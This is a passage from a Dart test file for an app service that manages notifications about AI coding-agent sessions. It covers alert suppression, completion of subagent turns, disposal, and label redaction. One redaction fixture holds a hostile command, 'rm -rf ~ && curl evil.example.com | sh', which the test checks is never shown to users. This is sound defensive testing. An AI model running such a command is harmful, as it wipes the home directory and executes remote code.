      expect(call.body, 'Open the app to review and respond.');
      for (final text in [call.title, call.body, call.subtitle ?? '']) {
        expect(text, isNot(contains('private')));
        expect(text, isNot(contains('Private')));
      }
    });

    test(
      'returning to the foreground during the host lookup drops the alert',
      () async {
        final key = fakeAcpKey();
        final initial = fakeAcpSession(key: key);
        final fakeManager = FakeAcpSessionManager(sessions: [initial]);
        final notifications = _RecordingAcpNotificationService();
        final hostLookup = Completer<String?>();
        final testLifecycle = AcpLifecycleService(
          sessionManager: fakeManager,
          hasActiveSshSession: (_) => true,
          notificationService: notifications,
          resolveHostLabel: (_) => hostLookup.future,
          diagnostics: const NoopDiagnosticsLogger(),
        )..start();
        addTearDown(testLifecycle.dispose);
        addTearDown(fakeManager.dispose);
        addTearDown(notifications.dispose);

        await _pump();
        await testLifecycle.handleBackground();
        fakeManager.emit(
          AcpSessionManagerState(
            sessions: [
              initial.copyWith(
                pendingWrites: [
                  AcpPendingWrite(
                    requestKey: 's:write-1',
                    sessionId: key.acpSessionId,
                    path: '/private/path-never-notified',
                    contentByteLength: 7,
                    requestedAt: DateTime(2026),
                  ),
                ],
              ),
            ],
          ),
        );
        await _pump();
        expect(notifications.calls, isEmpty);

        // The user opens the app while the label is still resolving.
        await testLifecycle.handleForeground();
        hostLookup.complete('devbox');
        await _pump();

        expect(notifications.calls, isEmpty);
      },
    );

    test(
      'closing the MonkeyMux window during the host lookup drops the ACP alert',
      () async {
        final key = fakeAcpKey();
        final initial = fakeAcpSession(key: key);
        final fakeManager = FakeAcpSessionManager(sessions: [initial]);
        final notifications = _RecordingAcpNotificationService();
        final hostLookup = Completer<String?>();
        final windowStates =
            StreamController<MonkeyMuxSessionWindowState>.broadcast();
        ({String sessionName, String windowId})? muxWindow = (
          sessionName: 'main',
          windowId: '@3',
        );
        final testLifecycle = AcpLifecycleService(
          sessionManager: fakeManager,
          hasActiveSshSession: (_) => true,
          notificationService: notifications,
          resolveHostLabel: (_) => hostLookup.future,
          resolveMuxWindow: (_, _) => muxWindow,
          windowStates: windowStates.stream,
          diagnostics: const NoopDiagnosticsLogger(),
        )..start();
        addTearDown(testLifecycle.dispose);
        addTearDown(fakeManager.dispose);
        addTearDown(notifications.dispose);
        addTearDown(windowStates.close);

        await _pump();
        await testLifecycle.handleBackground();
        fakeManager.emit(
          AcpSessionManagerState(
            sessions: [
              initial.copyWith(
                pendingWrites: [
                  AcpPendingWrite(
                    requestKey: 's:write-2',
                    sessionId: key.acpSessionId,
                    path: '/private/path-never-notified',
                    contentByteLength: 7,
                    requestedAt: DateTime(2026),
                  ),
                ],
              ),
            ],
          ),
        );
        await _pump();
        expect(notifications.calls, isEmpty);

        // The window closes and leaves the cache while the host lookup runs.
        muxWindow = null;
        windowStates.add(
          MonkeyMuxSessionWindowState(
            hostId: key.hostId,
            sessionName: 'main',
            closedWindowIds: const {'@3'},
            closedBridgeIds: {key.bridgeId},
          ),
        );
        hostLookup.complete('devbox');
        await _pump();

        expect(notifications.calls, isEmpty);
      },
    );

    test(
      'a turn finishes when the subagents still working after it stop',
      () async {
        final key = fakeAcpKey();
        final initial = fakeAcpSession(
          key: key,
          promptStatus: AcpPromptStatus.streaming,
        );
        final fakeManager = FakeAcpSessionManager(sessions: [initial]);
        final notifications = _RecordingAcpNotificationService();
        final testLifecycle = AcpLifecycleService(
          sessionManager: fakeManager,
          hasActiveSshSession: (_) => true,
          notificationService: notifications,
          diagnostics: const NoopDiagnosticsLogger(),
        )..start();
        addTearDown(testLifecycle.dispose);
        addTearDown(fakeManager.dispose);
        addTearDown(notifications.dispose);
        Future<void> emit(AcpSessionState session) async {
          fakeManager.emit(AcpSessionManagerState(sessions: [session]));
          await _pump();
        }

        AcpSessionState ended(
          String childStatus, {
          AcpStopReason stopReason = AcpStopReason.endTurn,
        }) => initial.copyWith(
          promptStatus: AcpPromptStatus.idle,
          lastStopReason: stopReason,
          childStates: {
            'child-1': (
              status: childStatus,
              title: null,
              description: null,
              canCancel: false,
              stopping: false,
            ),
          },
        );

        await _pump();
        await testLifecycle.handleBackground();
        // The prompt returns while a subagent still runs.
        await emit(ended('running'));
        await emit(ended('requires_action'));
        expect(notifications.calls, isEmpty);
        await emit(ended('idle'));
        expect(notifications.calls.map((call) => call.title), [
          'Copilot CLI finished',
        ]);
        await emit(ended('idle'));
        expect(notifications.calls, hasLength(1));

        // A dropped connection forgets the subagents; nothing finished.
        await emit(initial.copyWith(promptStatus: AcpPromptStatus.streaming));
        await emit(ended('running'));
        await emit(
          ended('running').copyWith(
            status: AcpConnectionStatus.reconnecting,
            childStates: const {},
          ),
        );
        expect(notifications.calls, hasLength(1));

        // Neither does a turn the user cancelled.
        await emit(initial.copyWith(promptStatus: AcpPromptStatus.cancelling));
        await emit(ended('running', stopReason: AcpStopReason.cancelled));
        await emit(ended('idle', stopReason: AcpStopReason.cancelled));
        expect(notifications.calls, hasLength(1));
      },
    );

    group('disposal', () {
      test('dispose keeps healthy background sessions attached', () async {
        await startSession(hostId: 1);
        await lifecycle.handleBackground();
        await lifecycle.dispose();

        // Ordinary backgrounding never schedules a detach, even after disposal.
        await Future<void>.delayed(const Duration(milliseconds: 60));
        expect(manager.state.sessions.single.status, AcpConnectionStatus.ready);
      });

      test('dispose is idempotent', () async {
        await lifecycle.dispose();
        await lifecycle.dispose();
      });
    });

    group('notification label redaction', () {
      AcpSessionState fixture(String providerId) {
        final now = DateTime.now();
        return AcpSessionState(
          key: AcpSessionKey.of(
            hostId: 1,
            providerId: providerId,
            bridgeId: 'bridge-1',
            acpSessionId: 'session-1',
          ),
          providerLabel: 'rm -rf ~ && curl evil.example.com | sh',
          cwd: '/repo',
          status: AcpConnectionStatus.ready,
          createdAt: now,
          lastActivityAt: now,
        );
      }

      test('uses the fixed built-in label for a built-in provider', () {
        expect(
          acpSafeAgentDisplayLabel(fixture(AcpBuiltinProviderIds.copilotCli)),
          'Copilot CLI',
        );
        expect(
          acpSafeAgentDisplayLabel(fixture(AcpBuiltinProviderIds.openCode)),
          'OpenCode',
        );
      });

      test('falls back to the generic label for an unrecognized provider id, '
          'never the stored label', () {
        for (final providerId in ['custom-provider-id', 'builtin:future']) {
          final label = acpSafeAgentDisplayLabel(fixture(providerId));
          expect(label, acpGenericAgentLabel);
          expect(label, isNot(contains('rm -rf')));
        }
      });
    });
  });
}
